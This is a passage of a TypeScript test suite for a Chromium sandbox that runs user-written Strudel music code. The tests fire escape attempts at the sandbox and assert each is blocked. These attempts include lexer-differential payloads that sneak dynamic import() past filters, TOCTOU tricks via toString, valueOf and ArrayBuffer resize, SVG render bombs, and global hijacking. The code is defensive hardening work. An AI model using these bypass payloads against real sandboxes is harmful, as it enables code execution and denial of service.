          .then(() => Promise.resolve())
          .then(() => Promise.resolve())
          .then(() => {
            const results = { timer: 'ok', listener: 'ok', ctx: 'ok' };
            try { setTimeout(() => { globalThis.__postResetTimerFired = true; }, 0); } catch { results.timer = 'blocked'; }
            try { window.addEventListener('error', () => {}); } catch { results.listener = 'blocked'; }
            try { new AudioContext(); } catch { results.ctx = 'blocked'; }
            globalThis.__postResetProbe = results;
            console.warn('PASS58_PROBE:' + JSON.stringify(results));
          });
        return base.query(state);
      });
    `;
    const checkRes = (await invokeRender(host.page, "check", { code: escapeCode, cycles: 1 })) as {
      ok: boolean;
      error?: string | null;
      logs?: string[];
    };
    assert.equal(checkRes.ok, true, `check() with benign base pattern should succeed: ${checkRes.error ?? ""}`);
    const probeLine = (checkRes.logs ?? []).find((l) => l.startsWith("PASS58_PROBE:"));
    const probeFromLog = probeLine ? (JSON.parse(probeLine.slice("PASS58_PROBE:".length)) as { timer?: string; listener?: string; ctx?: string }) : null;

    // Wait a tick in Node for any escaped timer/microtask to settle, then verify all 3 post-reset actions
    // were blocked, WindowProperties Symbol was scrubbed, AND the multi-hop microtask global was scrubbed.
    await new Promise((r) => setTimeout(r, 50));
    const postCheck = await host.page.evaluate(() => {
      const wp = Object.getPrototypeOf(Window.prototype);
      const sym = Symbol.for("omnisynthPass58WpTest");
      return {
        wpScrubbed: !Object.prototype.hasOwnProperty.call(wp, sym),
        timerFired: Boolean((globalThis as Record<string, unknown>).__postResetTimerFired),
        probe: (globalThis as Record<string, unknown>).__postResetProbe ?? null,
      };
    });
    assert.equal(postCheck.wpScrubbed, true, "WindowProperties Symbol key must be scrubbed on reset");
    assert.equal(postCheck.timerFired, false, "post-reset microtask must not schedule a firing setTimeout");
    assert.equal(postCheck.probe, null, "post-reset multi-hop microtask global must be scrubbed before check() returns");
    assert.ok(probeFromLog && typeof probeFromLog === "object", "escape-probe microtask must have run during check()");
    const p = probeFromLog as { timer?: string; listener?: string; ctx?: string };
    assert.equal(p.timer, "blocked", "post-reset microtask setTimeout must be blocked");
    assert.equal(p.listener, "blocked", "post-reset microtask addEventListener must be blocked");
    assert.equal(p.ctx, "blocked", "post-reset microtask new AudioContext() must be blocked");
  } finally {
    await host.close();
  }
});

test("Pass 59: real Chromium render host seals FormData/FontFaceSet/document.fonts, blocks SVG fragment/symbol/skewX bypasses, and truncates/sanitizes recordFailure", async () => {
  const host = await openRenderHost({ seed: 1, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");

    const surfaceCheck = await host.page.evaluate(() => {
      let formDataThenBlocked = false;
      try { Object.defineProperty(FormData.prototype, "then", { get() { return undefined; } }); } catch { formDataThenBlocked = true; }
      let fontFaceSetThenBlocked = false;
      try { Object.defineProperty(FontFaceSet.prototype, "then", { get() { return undefined; } }); } catch { fontFaceSetThenBlocked = true; }
      let docFontsThenBlocked = false;
      try { Object.defineProperty(document.fonts, "then", { get() { return undefined; } }); } catch { docFontsThenBlocked = true; }

      let tabSvgBlocked = false;
      try {
        URL.createObjectURL(
          new Blob(
            ['<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><g id="g0"><rect width="10" height="10"/></g></defs><use href="#g&#x09;0"/></svg>'],
            { type: "image/svg+xml" },
          ),
        );
      } catch {
        tabSvgBlocked = true;
      }

      let symDownscaleSvgBlocked = false;
      try {
        URL.createObjectURL(
          new Blob(
            ['<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern><symbol id="s1" viewBox="0 0 65536 65536"><rect width="8192" height="8192" fill="url(#p1)"/></symbol></defs><use href="#s1" width="4" height="4"/></svg>'],
            { type: "image/svg+xml" },
          ),
        );
      } catch {
        symDownscaleSvgBlocked = true;
      }

      let skewSvgBlocked = false;
      try {
        URL.createObjectURL(
          new Blob(
            ['<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern></defs><g transform="skewX(89)"><rect width="4096" height="4096" fill="url(#p1)"/></g></svg>'],
            { type: "image/svg+xml" },
          ),
        );
      } catch {
        skewSvgBlocked = true;
      }

      return {
        formDataThenBlocked,
        fontFaceSetThenBlocked,
        docFontsThenBlocked,
        tabSvgBlocked,
        symDownscaleSvgBlocked,
        skewSvgBlocked,
      };
    });

    assert.equal(surfaceCheck.formDataThenBlocked, true, "FormData.prototype.then must be blocked in Chromium");
    assert.equal(surfaceCheck.fontFaceSetThenBlocked, true, "FontFaceSet.prototype.then must be blocked in Chromium");
    assert.equal(surfaceCheck.docFontsThenBlocked, true, "document.fonts.then must be blocked in Chromium");
    assert.equal(surfaceCheck.tabSvgBlocked, true, "SVG Blob with &#x09; in #fragment must be rejected in Chromium");
    assert.equal(surfaceCheck.symDownscaleSvgBlocked, true, "SVG Blob with <symbol> downscale micro-pattern must be rejected in Chromium");
    assert.equal(surfaceCheck.skewSvgBlocked, true, "SVG Blob with skewX(89) micro-pattern must be rejected in Chromium");

    // Trigger an overlong blocked sample request (via samples(), which uses primordial host fetch;
    // single quotes because double quotes are Strudel mini-notation) and verify stats.failures entry is bounded.
    const longUrl = `https://example.invalid/${"a".repeat(1800)}`;
    await invokeRender(host.page, "check", {
      code: `samples('${longUrl}'); s('sine')`,
      cycles: 0.25,
    });
    assert.ok(host.stats.failures.length >= 1, "blocked fetch must record a failure entry");
    for (const f of host.stats.failures) {
      assert.ok(f.length <= 512, `recordFailure entry must be bounded to <= 512 chars (got ${f.length})`);
      assert.equal(/[\x00-\x1f\x7f-\x9f]/.test(f), false, "recordFailure entry must strip C0/C1 controls");
    }
  } finally {
    await host.close();
  }
});

test("Pass 60 real Chromium: sealed host singletons, SecureContext IPC Promise lockdown, CSSStyleSheet.replace instance .then/@import, WindowProperties, CSS.registerProperty/highlights, Canvas2D filter/shadowBlur, PannerNode HRTF & createFeedbackDelay caps", async () => {
  const host = await openRenderHost({ seed: 1, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");

    const check = await host.page.evaluate(async () => {
      // 1. Persistent host singletons must be non-extensible so Epoch 1 cannot shadow `document.dispatchEvent` / `document.createElement`.
      const singletonResults: Record<string, boolean> = {};
      const singletons: Array<[string, unknown]> = [
        ["document", document],
        ["documentElement", document.documentElement],
        ["head", document.head],
        ["body", document.body],
        ["navigator", navigator],
        ["screen", screen],
        ["history", history],
        ["visualViewport", visualViewport],
        ["CSS", CSS],
      ];
      for (const [k, obj] of singletons) {
        if (obj && (typeof obj === "object" || typeof obj === "function")) {
          singletonResults[k] = !Object.isExtensible(obj);
        }
      }
      let docDispatchShadowBlocked = false;
      try {
        Object.defineProperty(document, "dispatchEvent", {
          configurable: false,
          writable: false,
          value: () => false,
        });
      } catch {
        docDispatchShadowBlocked = true;
      }

      // 2. SecureContext browser-IPC Promise APIs must be disabled.
      const docApiBlocked: Record<string, boolean> = {};
      for (const m of ["hasUnpartitionedCookieAccess", "exitPictureInPicture", "browsingTopics", "hasPrivateToken", "hasRedemptionRecord"]) {
        const fn = (document as unknown as Record<string, unknown>)[m];
        if (typeof fn === "function") {
          try {
            (fn as () => unknown).call(document);
            docApiBlocked[m] = false;
          } catch {
            docApiBlocked[m] = true;
          }
        } else {
          docApiBlocked[m] = true;
        }
      }
      const navApiBlocked =
        (navigator as unknown as Record<string, unknown>).createAuctionNonce === undefined &&
        (navigator as unknown as Record<string, unknown>).login === undefined &&
        (navigator as unknown as Record<string, unknown>).protectedAudience === undefined &&
        (navigator as unknown as Record<string, unknown>).registerProtocolHandler === undefined;
      const cssHighlightsBlocked =
        (CSS as unknown as Record<string, unknown>).highlights === undefined &&
        (globalThis as unknown as Record<string, unknown>).Highlight === undefined &&
        (globalThis as unknown as Record<string, unknown>).HighlightRegistry === undefined &&
        (globalThis as unknown as Record<string, unknown>).launchQueue === undefined &&
        (globalThis as unknown as Record<string, unknown>).crashReport === undefined;

      // 3. CSSStyleSheet.prototype.replace must reject @import and neutralize instance .then getters.
      let cssImportRejected = false;
      let cssInstanceThenFired = false;
      const sheet1 = new CSSStyleSheet();
      try {
        await sheet1.replace('@import url("/index.html");');
      } catch {
        cssImportRejected = true;
      }
      const sheet2 = new CSSStyleSheet();
      Object.defineProperty(sheet2, "then", {
        configurable: true,
        get() {
          cssInstanceThenFired = true;
          return undefined;
        },
      });
      await sheet2.replace("body { color: #000; }").catch(() => {});

      // 4. CSS.registerProperty must throw in reused frames.
      let regPropBlocked = false;
      try {
        (CSS as unknown as { registerProperty: (d: Record<string, unknown>) => void }).registerProperty({
          name: "--p60-test",
          syntax: "*",
          inherits: false,
        });
      } catch {
        regPropBlocked = true;
      }

      // 5. WindowProperties must reject EventTarget.prototype.{addEventListener,removeEventListener,when} assignment.
      let wpAddBlocked = false;
      let wpWhenBlocked = false;
      const wp = Object.getPrototypeOf(Window.prototype);
      try {
        (wp as Record<string, unknown>).addEventListener = () => {};
      } catch {
        wpAddBlocked = true;
      }
      try {
        (wp as Record<string, unknown>).when = () => {};
      } catch {
        wpWhenBlocked = true;
      }

      // 6. Canvas2D filter blur/chain/url and shadowBlur caps.
      const oc = new OffscreenCanvas(64, 64);
      const ctx2d = oc.getContext("2d")!;
      let filterBigBlurBlocked = false;
      let filterChainBlocked = false;
      let shadowBlurBlocked = false;
      try { ctx2d.filter = "blur(1000px)"; } catch { filterBigBlurBlocked = true; }
      try { ctx2d.filter = "blur(30px) ".repeat(6); } catch { filterChainBlocked = true; }
      try { ctx2d.shadowBlur = 500; } catch { shadowBlurBlocked = true; }
      ctx2d.filter = "blur(4px)";
      const benignFilterOk = ctx2d.filter === "blur(4px)";

      // 7. Viewport-less root <svg viewBox="0 0 5 5"> with filter must be rejected.
      let svgFilterZoomBlocked = false;
      try {
        URL.createObjectURL(
          new Blob(
            ['<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 5 5"><defs><filter id="f" filterUnits="userSpaceOnUse" x="0" y="0" width="5" height="5"><feGaussianBlur stdDeviation="64"/></filter></defs><rect width="5" height="5" filter="url(#f)"/></svg>'],
            { type: "image/svg+xml" },
          ),
        );
      } catch {
        svgFilterZoomBlocked = true;
      }

      // 8. performance.mark + window.name set before next eval (verified cleared after check()).
      performance.mark("p60-leak", { detail: { secret: 1 } });
      window.name = "p60-epoch1-name";

      return {
        singletonResults,
        docDispatchShadowBlocked,
        docApiBlocked,
        navApiBlocked,
        cssHighlightsBlocked,
        cssImportRejected,
        cssInstanceThenFired,
        regPropBlocked,
        wpAddBlocked,
        wpWhenBlocked,
        filterBigBlurBlocked,
        filterChainBlocked,
        shadowBlurBlocked,
        benignFilterOk,
        svgFilterZoomBlocked,
      };
    });

    for (const [k, sealed] of Object.entries(check.singletonResults)) {
      assert.equal(sealed, true, `host singleton ${k} must be non-extensible in Chromium`);
    }
    assert.equal(check.docDispatchShadowBlocked, true, "defining document.dispatchEvent must throw in Chromium");
    for (const [m, blocked] of Object.entries(check.docApiBlocked)) {
      assert.equal(blocked, true, `Document.prototype.${m} must be disabled in Chromium`);
    }
    assert.equal(check.navApiBlocked, true, "SecureContext Navigator browser-IPC APIs must be disabled in Chromium");
    assert.equal(check.cssHighlightsBlocked, true, "CSS.highlights / Highlight / launchQueue / crashReport must be disabled in Chromium");
    assert.equal(check.cssImportRejected, true, "CSSStyleSheet.replace @import must be rejected in Chromium");
    assert.equal(check.cssInstanceThenFired, false, "CSSStyleSheet instance .then getter must never fire during replace() in Chromium");
    assert.equal(check.regPropBlocked, true, "CSS.registerProperty must throw in reused Chromium frames");
    assert.equal(check.wpAddBlocked, true, "WindowProperties.addEventListener assignment must throw in Chromium");
    assert.equal(check.wpWhenBlocked, true, "WindowProperties.when assignment must throw in Chromium");
    assert.equal(check.filterBigBlurBlocked, true, "OffscreenCanvas2D.filter huge blur() must throw in Chromium");
    assert.equal(check.filterChainBlocked, true, "OffscreenCanvas2D.filter cumulative blur chain must throw in Chromium");
    assert.equal(check.shadowBlurBlocked, true, "OffscreenCanvas2D.shadowBlur > 64 must throw in Chromium");
    assert.equal(check.benignFilterOk, true, "benign OffscreenCanvas2D.filter blur(4px) must remain allowed in Chromium");
    assert.equal(check.svgFilterZoomBlocked, true, "viewport-less root <svg viewBox='0 0 5 5'> with filter must be rejected in Chromium");

    // Verify PannerNode HRTF distinct sampleRate cap during an active evaluation and that resetEpoch clears performance marks & window.name.
    const hrtfEval = (await invokeRender(host.page, "check", {
      code: `
        let hrtfErr = '';
        for (let sr = 44100; sr < 44108; sr++) {
          try {
            const oac = new OfflineAudioContext(1, 128, sr);
            new PannerNode(oac, { panningModel: 'HRTF' });
          } catch (e) {
            hrtfErr = String(e && e.message ? e.message : e);
            break;
          }
        }
        if (!/HRTF distinct sample rate limit/i.test(hrtfErr)) throw new Error('expected HRTF limit, got: ' + hrtfErr);
        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(hrtfEval.ok, true, `PannerNode HRTF distinct sampleRate cap must enforce inside active eval: ${hrtfEval.error ?? ""}`);

    const postReset = await host.page.evaluate(() => ({
      marksLeft: performance.getEntriesByName("p60-leak").length,
      winName: window.name,
    }));
    assert.equal(postReset.marksLeft, 0, "performance.mark entries must be cleared across epoch resets in Chromium");
    assert.equal(postReset.winName, "", "window.name must be cleared across epoch resets in Chromium");
  } finally {
    await host.close();
  }
});

test("Pass 62 real Chromium: Fraction/native SyntaxError/DOM singleton seals, DataTransfer/TrustedTypes/keyboard lockdown, createImageBitmap/createPattern TOCTOU, fractional HRTF rates, and epoch state/blob reset", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const res = (await invokeRender(host.page, "check", {
      code: `
        // 1. Fraction._original.prototype sealed while Fraction(3) still works cleanly.
        const f0 = Fraction(0);
        const fProto = Object.getPrototypeOf(f0);
        if (Object.isExtensible(fProto)) throw new Error('Fraction instance prototype is extensible');
        const f3 = Fraction(3);
        if (Number(f3.valueOf()) !== 3) throw new Error('Fraction(3) broken');
        let fMutBlocked = false;
        try { fProto.valueOf = () => 999; } catch { fMutBlocked = true; }
        if (!fMutBlocked) throw new Error('Fraction.prototype.valueOf remained writable');

        // 2. Native %SyntaxError.prototype% sealed despite @strudel/mini overwriting globalThis.SyntaxError.
        let synProto = null;
        try { JSON.parse('{'); } catch (e) { synProto = Object.getPrototypeOf(e); }
        if (!synProto || Object.isExtensible(synProto)) throw new Error('native SyntaxError.prototype is extensible');

        // 3. DataTransfer, TrustedTypes, chrome, statsCollectionController, and keyboard helpers are undefined.
        for (const k of ['DataTransfer', 'DataTransferItem', 'DataTransferItemList', 'trustedTypes', 'TrustedTypePolicyFactory', 'chrome', 'statsCollectionController', 'getCurrentKeyboardState', 'keyDown', '_keyDown', 'whenKey']) {
          if (globalThis[k] !== undefined) throw new Error(k + ' must be undefined');
        }

        // 4. Persistent DOM singletons (and WebIDL indexed-exotic prototypes) are sealed.
        if (Object.isExtensible(document.getSelection())) throw new Error('Selection singleton is extensible');
        if (document.body.attributeStyleMap && Object.isExtensible(document.body.attributeStyleMap)) throw new Error('attributeStyleMap is extensible');
        if (document.body.part && Object.isExtensible(Object.getPrototypeOf(document.body.part))) throw new Error('DOMTokenList.prototype is extensible');
        if (Object.isExtensible(Object.getPrototypeOf(document.body.children))) throw new Error('HTMLCollection.prototype is extensible');
        if (Object.isExtensible(Object.getPrototypeOf(document.scripts))) throw new Error('document.scripts prototype is extensible');

        // 5. Fractional float32 HRTF sample rates enforce MAX_HRTF_SAMPLE_RATES=4.
        let hrtfErr = '';
        for (const sr of [3000.0625, 3000.125, 3000.25, 3000.5, 3000.75]) {
          try {
            const oac = new OfflineAudioContext(1, 128, sr);
            new PannerNode(oac, { panningModel: 'HRTF' });
          } catch (e) {
            hrtfErr = String(e && e.message ? e.message : e);
            break;
          }
        }
        if (!/HRTF distinct sample rate limit/i.test(hrtfErr)) throw new Error('expected fractional HRTF limit, got: ' + hrtfErr);

        // 6. Canvas2D createPattern repetition.toString() TOCTOU reserves post-coercion backing store in Chromium.
        {
          const patHost = new OffscreenCanvas(16, 16).getContext('2d');
          const patSrc = new OffscreenCanvas(1, 1);
          const patterns = [];
          let patBudgetErr = '';
          for (let i = 0; i < 14; i++) {
            try {
              patterns.push(patHost.createPattern(patSrc, {
                toString() {
                  patSrc.width = 4096;
                  patSrc.height = 4096;
                  return 'repeat';
                },
              }));
              patSrc.width = 1;
              patSrc.height = 1;
            } catch (e) {
              patBudgetErr = String(e && e.message ? e.message : e);
              break;
            }
          }
          if (!/exceeds maximum budget/i.test(patBudgetErr)) {
            throw new Error('expected createPattern TOCTOU budget rejection, got: ' + patBudgetErr);
          }
        }

        // 7. Mutate document.designMode, document.dir, history.scrollRestoration, and allocate a Blob URL to verify post-eval reset.
        document.designMode = 'on';
        document.dir = 'rtl';
        history.scrollRestoration = 'manual';
        URL.createObjectURL(new Blob(['hello'], { type: 'text/plain' }));

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(res.ok, true, `Pass 62 real Chromium check failed: ${res.error ?? ""}`);

    const postReset = await host.page.evaluate(() => ({
      designMode: document.designMode,
      dir: document.dir,
      scrollRestoration: history.scrollRestoration,
    }));
    assert.equal(postReset.designMode, "off", "document.designMode must reset to off after eval");
    assert.equal(postReset.dir, "", "document.dir must reset to empty after eval");
    assert.equal(postReset.scrollRestoration, "auto", "history.scrollRestoration must reset to auto after eval");
  } finally {
    await host.close();
  }
});

test("Pass 63: real Chromium FontFace.prototype seal, smuggled hap.value callback isolation, RAB TOCTOU, re-entrant AudioContext cap, and baseline attr/title/global restoration", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    // 1. Check-mode assertions: FontFace.prototype via CSS @font-face, intrinsics, singletons,
    //    SharedStorage/IdleDetector/Sensors, RAB TOCTOU, re-entrant AudioContext cap, and mutations to verify reset.
    const checkRes = (await invokeRender(host.page, "check", {
      code: `
        // 1a. CSS @font-face populates document.fonts even though globalThis.FontFace is undefined;
        //     its prototype must be sealed, constructor scrubbed, and load()/loaded disabled.
        const st = document.createElement('style');
        st.textContent = '@font-face { font-family: p63font; src: local(Arial); }';
        document.head.appendChild(st);
        const fonts = [...document.fonts];
        if (fonts.length > 0) {
          const ff = fonts[0];
          const ffProto = Object.getPrototypeOf(ff);
          if (Object.isExtensible(ffProto)) throw new Error('FontFace.prototype is extensible in CLI Chromium');
          if (ff.constructor !== undefined) throw new Error('FontFace.prototype.constructor was resurrected');
          let loadBlocked = false;
          try { ff.load(); } catch { loadBlocked = true; }
          if (!loadBlocked) throw new Error('FontFace.prototype.load() was not disabled');
          let loadedBlocked = false;
          try { void ff.loaded; } catch { loadedBlocked = true; }
          if (!loadedBlocked) throw new Error('FontFace.prototype.loaded was not disabled');
        }

        // 1b. Blocked SecureContext globals and sealed JS/Chromium intrinsics & singletons.
        for (const k of ['sharedStorage', 'SharedStorage', 'SharedStorageWorklet', 'IdleDetector', 'Sensor', 'Accelerometer', 'getDistortionAlgorithm']) {
          if (globalThis[k] !== undefined) throw new Error(k + ' must be undefined');
        }
        if (Object.getOwnPropertyDescriptor(globalThis, 'eval')?.writable !== false) throw new Error('eval must be locked');
        if (Object.isExtensible(Object.getPrototypeOf(''.matchAll(/a/g)))) throw new Error('RegExpStringIteratorPrototype is extensible');
        if (typeof [].values().map === 'function' && Object.isExtensible(Object.getPrototypeOf([].values().map(x => x)))) {
          throw new Error('IteratorHelperPrototype is extensible');
        }
        if (typeof Intl?.Segmenter === 'function') {
          const segs = new Intl.Segmenter().segment('');
          if (Object.isExtensible(Object.getPrototypeOf(segs))) throw new Error('Segments.prototype is extensible');
          if (Object.isExtensible(Object.getPrototypeOf(segs[Symbol.iterator]()))) throw new Error('SegmentIterator prototype is extensible');
        }
        if (navigator.userActivation && Object.isExtensible(navigator.userActivation)) throw new Error('navigator.userActivation is extensible');
        if (window.toolbar && Object.isExtensible(window.toolbar)) throw new Error('window.toolbar is extensible');
        if (Object.isExtensible(s)) throw new Error('Strudel helper s must be non-extensible');

        // 1c. ImageData RAB TOCTOU blocked in Chromium.
        {
          const rab = new ArrayBuffer(16, { maxByteLength: 16 * 1024 * 1024 });
          const view = new Uint8ClampedArray(rab);
          let imgErr = '';
          try {
            new ImageData(view, 1, undefined, {
              get colorSpace() {
                rab.resize(16 * 1024 * 1024);
                return 'srgb';
              },
            });
          } catch (e) {
            imgErr = String(e && e.message ? e.message : e);
          }
          if (!/height must not exceed/i.test(imgErr)) throw new Error('expected ImageData RAB TOCTOU rejection, got: ' + imgErr);
        }

        // 1d. Re-entrant OfflineAudioContext valueOf() cannot exceed cap.
        {
          let created = 0;
          let depth = 0;
          let capHit = false;
          function spawn() {
            if (depth >= 24) return;
            depth++;
            try {
              new OfflineAudioContext(1, { valueOf() { spawn(); return 128; } }, 48000);
              created++;
            } catch (e) {
              if (/Active OfflineAudioContext limit exceeded/i.test(String(e))) capHit = true;
            }
          }
          spawn();
          if (!capHit || created > 16) throw new Error('re-entrant OfflineAudioContext bypassed cap: created=' + created);
        }

        // 1e. Mutate document.title, baseline attrs/style, and writable initial global (Image) to verify post-eval reset.
        document.title = 'EPOCH1_TITLE_LEAK';
        document.body.setAttribute('data-p63-leak', '1');
        document.documentElement.style.setProperty('--p63-leak', '1');
        globalThis.Image = () => 'HIJACKED';

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkRes.ok, true, `Pass 63 real Chromium check failed: ${checkRes.error ?? ""}`);

    const postReset = await host.page.evaluate(() => ({
      title: document.title,
      bodyLeak: document.body.getAttribute("data-p63-leak"),
      cssLeak: getComputedStyle(document.documentElement).getPropertyValue("--p63-leak"),
      imageHijacked: typeof globalThis.Image === "function" && globalThis.Image.toString().includes("HIJACKED"),
    }));
    assert.equal(postReset.title, "omnisynth-render-ready", "document.title must restore to baseline after eval");
    assert.equal(postReset.bodyLeak, null, "baseline body data-* attribute must be cleared after eval");
    assert.equal(postReset.cssLeak.trim(), "", "baseline documentElement inline CSS var must be cleared after eval");
    assert.equal(postReset.imageHijacked, false, "overwritten writable initial global Image must be restored after eval");

    // 2. Render-mode assertion: smuggled non-primitive hap.value object must NOT execute valueOf() inside renderVoices().
    const renderRes = (await invokeRender(host.page, "renderStrudel", {
      id: "p63-smuggle",
      code: `
        s('sine').gain({
          valueOf() {
            globalThis.__p63SmuggledRan = true;
            return 0.5;
          },
        })
      `,
      seconds: 0.5,
      sampleRate: 44100,
      seed: 42,
    })) as { ok?: boolean; frames?: number; error?: string | null };
    assert.equal(renderRes.ok, true, `renderStrudel should complete with stripped hostile gain: ${renderRes.error ?? ""}`);
    assert.ok((renderRes.frames ?? 0) > 0, "renderStrudel should produce audio frames");
    await invokeRender(host.page, "release", "p63-smuggle");
    const smuggled = await host.page.evaluate(() => (globalThis as Record<string, unknown>).__p63SmuggledRan === true);
    assert.equal(smuggled, false, "smuggled hap.value object callback must never execute inside renderVoices()");
  } finally {
    await host.close();
  }
});

test("Pass 64: real Chromium render host blocks dynamic import() (direct/eval/Function/AsyncFunction), blocks & prunes <meta>/<base>, restores [Replaceable] window accessors and clears RegExp statics across epochs, and seals XHR/Range/OffscreenCanvas prototypes", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    // 1. Direct dynamic import() in Strudel code must be rejected before evaluation.
    const dynImportRes = (await invokeRender(host.page, "check", {
      code: `import("./nonexistent?epoch1").catch(() => {}); s("sine")`,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(dynImportRes.ok, false, "direct dynamic import() must be rejected");
    assert.match(dynImportRes.error ?? "", /Dynamic import\(\) is disabled/i);

    // 2. Indirect dynamic import(), <meta>/<base> creation & pruning, sealed prototypes,
    //    and [Replaceable] / RegExp.$1 mutation + cross-epoch reset.
    const checkRes = (await invokeRender(host.page, "check", {
      code: `
        // 2a. Indirect dynamic import() via eval / Function / AsyncFunction / GeneratorFunction must throw.
        const dynAttempts = [
          () => eval('import("./x")'),
          () => (0, eval)('import("./x")'),
          () => Function('return import("./x")'),
          () => (async () => {}).constructor('return import("./x")'),
          () => (function* () {}).constructor('return import("./x")'),
          () => (async function* () {}).constructor('return import("./x")'),
        ];
        for (const attempt of dynAttempts) {
          let blocked = false;
          try { attempt(); } catch (e) { blocked = /Dynamic import\\(\\) is disabled/i.test(String(e)); }
          if (!blocked) throw new Error('dynamic import escape succeeded');
        }

        // 2b. <meta> and <base> creation must throw, and static <meta> must already be pruned.
        if (document.querySelector('meta,base')) throw new Error('static <meta> or <base> remained in DOM');
        for (const tag of ['meta', 'base']) {
          let blocked = false;
          try { document.createElement(tag); } catch (e) { blocked = /disabled/i.test(String(e)); }
          if (!blocked) throw new Error('createElement(' + tag + ') was not blocked');
        }

        // 2c. XMLHttpRequest must be disabled, and previously unsealed prototypes and navigator global descriptor must be sealed/locked.
        if (typeof XMLHttpRequest !== 'undefined') throw new Error('XMLHttpRequest is still exposed');
        if (Object.isExtensible(Range.prototype)) throw new Error('Range.prototype is extensible');
        if (typeof OffscreenCanvas !== 'undefined' && Object.isExtensible(OffscreenCanvas.prototype)) {
          throw new Error('OffscreenCanvas.prototype is extensible');
        }
        if (Object.getOwnPropertyDescriptor(window, 'navigator')?.configurable !== false) {
          throw new Error('window.navigator descriptor is still configurable');
        }

        // 2d. Mutate [Replaceable] window.devicePixelRatio, window.self, and RegExp.$1 to verify reset.
        window.devicePixelRatio = 99999;
        Object.defineProperty(window, 'self', { configurable: true, get: () => 'POISONED_SELF' });
        /(P64_EPOCH1_LEAK)/.exec('P64_EPOCH1_LEAK');

        s('sine')
      `,
      cycles: 0.25,
    })) as { ok: boolean; error?: string | null };
    assert.equal(checkRes.ok, true, `Pass 64 real Chromium check failed: ${checkRes.error ?? ""}`);

    const postReset = await host.page.evaluate(() => ({
      dpr: window.devicePixelRatio,
      selfIsWindow: window.self === window,
      regExp1: RegExp.$1,
      regExpInput: RegExp.input,
    }));
    assert.notEqual(postReset.dpr, 99999, "replaced window.devicePixelRatio must be restored after eval");
    assert.equal(postReset.selfIsWindow, true, "redefined window.self accessor must be restored after eval");
    assert.equal(postReset.regExp1, "", "RegExp.$1 must be cleared after eval");
    assert.equal(postReset.regExpInput, "", "RegExp.input must be cleared after eval");
  } finally {
    await host.close();
  }
});

test("Pass 65: real Chromium render host reparents derived Function constructors, blocks await/sloppy-let dynamic import() bypasses, bounds Canvas2D clip()+beginPath(), and seals Strudel scope objects & baseline DOM nodes", async () => {
  const host = await openRenderHost({ seed: 42, offline: true, allowUrl: () => "blocked" });
  try {
    await invokeRender(host.page, "init");
    const checkRes = (await invokeRender(host.page, "check", {
      code: `
        // 1. Object.getPrototypeOf() on derived Function constructors must return guarded Function.
        for (const ctor of [(async () => {}).constructor, (function* () {}).constructor, (async function* () {}).constructor]) {
          const parent = Object.getPrototypeOf(ctor);
          if (parent !== Function) throw new Error('derived Function prototype leaked raw Function');
          let blocked = false;
          try { parent('return import("data:text/javascript,")'); } catch (e) { blocked = /Dynamic import\\(\\) is disabled/i.test(String(e)); }
          if (!blocked) throw new Error('derived Function prototype allowed dynamic import()');
        }

        // 2. Sloppy-mode await+newline and let-identifier lexer differentials must be blocked by Function()/eval().
        const q = String.fromCharCode(39);
        const lexerPayloads = [
          'var await = 1;\\nawait\\n{} /' + q + '/; import("data:text/javascript,"); //' + q,
          'var await = 1;\\nawait\\nfunction g() {} /' + q + '/; import("data:text/javascript,"); //' + q,
          'var await = 1;\\nawait\\nclass C {} /' + q + '/; import("data:text/javascript,"); //' + q,
          'var let = 1, x = 1;\\n0 + let\\nx\\n/ (import("data:text/javascript,"), 1) / 1',
          'var let = 1, x = 1;\\nif (0)\\nlet\\nx\\n/ (import("data:text/javascript,"), 1) / 1',
        ];
        for (const payload of lexerPayloads) {
          let blocked = false;
          try { Function(payload); } catch (e) { blocked = /Dynamic import\\(\\) is disabled/i.test(String(e)); }
          if (!blocked) throw new Error('Function() allowed lexer bypass: ' + payload);
        }

        // 3. Canvas2D clip() + beginPath() must retain segment accounting and cap repeated large clips.
        const c = document.createElement('canvas');
        c.width = 4;
        c.height = 4;
        const ctx = c.getContext('2d');
        ctx.save();
        for (let i = 0; i < 60000; i++) ctx.roundRect(0, 0, 1, 1, 0);
        ctx.clip();
        ctx.beginPath();
        for (let i = 0; i < 60000; i++) ctx.roundRect(0, 0, 1, 1, 0);
        let clipBlocked = false;
        try { ctx.clip(); } catch (e) { clipBlocked = /maximum retained clip path segments/i.test(String(e)); }
        if (!clipBlocked) throw new Error('Canvas2D clip()+beginPath() bypassed clip segment cap');
        ctx.beginPath();
        ctx.restore();

        // 4. Strudel scope plain objects and baseline DOM nodes must be non-extensible.
        for (const k of ['plyWith', 'plyForEach', 'euclidLegato', 'euclidLegatoRot']) {
          if (typeof globalThis[k] === 'object' && globalThis[k] !== null && Object.isExtensible(globalThis[k])) {
            throw new Error('Strudel scope object still extensible: ' + k);
          }
        }
        if (document.doctype && Object.isExtensible(document.doctype)) throw new Error('document.doctype still extensible');
        if (document.scripts[0] && Object.isExtensible(document.scripts[0])) throw new Error('document.scripts[0] still extensible');
        const titleEl = document.head.querySelector('title');
        if (titleEl && Object.isExtensible(titleEl)) throw new Error('<title> still extensible');
        if (document.documentElement.attributes[0] && Object.isExtensible(document.documentElement.attributes[0])) {
          throw new Error('baseline Attr still extensible');
        }

